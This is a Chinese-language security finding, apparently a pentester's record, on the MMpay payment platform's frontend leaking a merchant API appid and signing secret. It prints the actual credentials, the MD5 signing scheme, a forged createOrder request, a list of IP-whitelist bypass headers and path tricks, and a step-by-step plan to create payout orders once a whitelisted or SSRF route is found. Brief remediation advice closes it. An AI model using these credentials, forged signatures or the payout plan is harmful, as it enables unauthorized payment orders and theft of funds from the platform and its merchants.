# 商户开放 API 凭证硬编码（appid + 签名密钥）

## 概述
MMpay 支付平台玩家端懒加载 chunk `createPaymentOrder-<hash>.js` 硬编码了商户开放 API 的 appid 与签名密钥。任何能加载前端的人都能离线伪造合法签名，调用 `/v1/Open/*`（代收下单、代付、订单查询）。

- appid: `WoFVmteJ2PD9Q0bjiZkR`
- Secret: `WLQ2VVBWJlBtRbLYKYnxfqjGDfDr9FUU`
- 签名: `sign = MD5( 参数名 key 字典序升序拼接各参数值 + Secret )`

> 上述为 2026-11-12 从公开前端 chunk 提取的历史值（前端本就公开，非窃取）。使用前先现场复核，平台可能已轮换；同套 MMpay 模板的其他白标站 appid/Secret 不同，需各自从 chunk 提取。

## 证据（前端源码原文）
```js
t.appid="WoFVmteJ2PD9Q0bjiZkR";
const e=Object.entries(t).sort((d,c)=>d[0].localeCompare(c[0])).reduce(...);
let s=""; for(let d in e) s+=e[d];
s+="WLQ2VVBWJlBtRbLYKYnxfqjGDfDr9FUU";
let i=l.md5(s); t.sign=i.toString();
C.apiCreateOrder(t)   // POST /v1/Open/createOrder
```
`payment-<hash>.js`: `apiCreateOrder(e){return r.post("/v1/Open/createOrder",e)}`

## 复现（实测）
1. `GET https://<FRONT_HOST>/assets/js/createPaymentOrder-<hash>.js` 取 appid/Secret 与算法（hash 随发版变化，先从首页 HTML 的 `/assets/js/*.js` 列表定位）。
2. 复算签名实例：
```
signbase = 1.00WoFVmteJ2PD9Q0bjiZkRUSDhttps://dapi.mmpay123.com/v1/PayNotify/Failhttps://dapi.mmpay123.com/v1/PayNotify/testNotify9PJrFPM993z9SwdcqYzuCASHhttps://dapi.mmpay123.com/v1/PayNotify/SuccessWLQ2VVBWJlBtRbLYKYnxfqjGDfDr9FUU
sign = 871704e39c09423e91d39523baa213a3
```
3. `POST https://<API_HOST>/v1/Open/createOrder`（JSON: appid/amount/currency/orderId/payment_method/notify_url/success_url/fail_url/sign）
   实测 -> `{"code":300087,"msg":"IP不在白名单内，访问受限，请联系管理员"}`。

## 受影响的接口（均存在，均被 IP 白名单拦）
- `/v1/Open/createOrder`（代收下单）
- `/v1/Open/createPayout`（代付）
- `/v1/Open/queryOrder`（订单查询）

## 白名单绕过尝试（均失败，已证否）
X-Forwarded-For / X-Real-IP / CF-Connecting-IP / True-Client-IP / X-Client-IP / Forwarded / X-Originating-IP / Client-IP（填 127.0.0.1、47.254.23.80、组合值）；X-Original-URL / X-Rewrite-URL；路径变体 `/v1//Open/`、`//v1/Open/`、`%63reatePayout`、`./`；前端域不反代 `/v1`（openresty 404）。错误签名同样先返回 300087 → **IP 校验先于签名校验**。

## 影响与当前状态
凭证可离线伪造任意 Open API 签名。配合平台侧 `needReview=0`、派单模式（未授权 `/v1/ConfigData/getData` 可读，见同目标条目 mmpay-dapi-configdata-getdata-unauth-dispatch-system-setting），一旦从白名单源 IP（或经 SSRF/内网跳板）发起即可直接创建代收/代付订单。
本轮结论：**凭证泄露成立，资金面未打通**，唯一卡点是源 IP 白名单（300087）。

## 后续打法（拿到白名单出口时）
1. 先 `createOrder` 小额（1.00 USD）验通，确认返回 orderId/收银台 URL。
2. 再试 `createPayout` 最小额，跟踪落地状态（不要以受理成功当到账，需查订单状态与回调/对账）。
3. `queryOrder` 用于轮询状态；记录 notify_url 回调是否回连。

## 修复建议
1. 签名密钥移出前端，改服务端签发/非对称签名。
2. 轮换 appid/Secret 并审计该 appid 历史调用。
3. IP 白名单不可作为唯一防护，叠加时间戳与重放保护。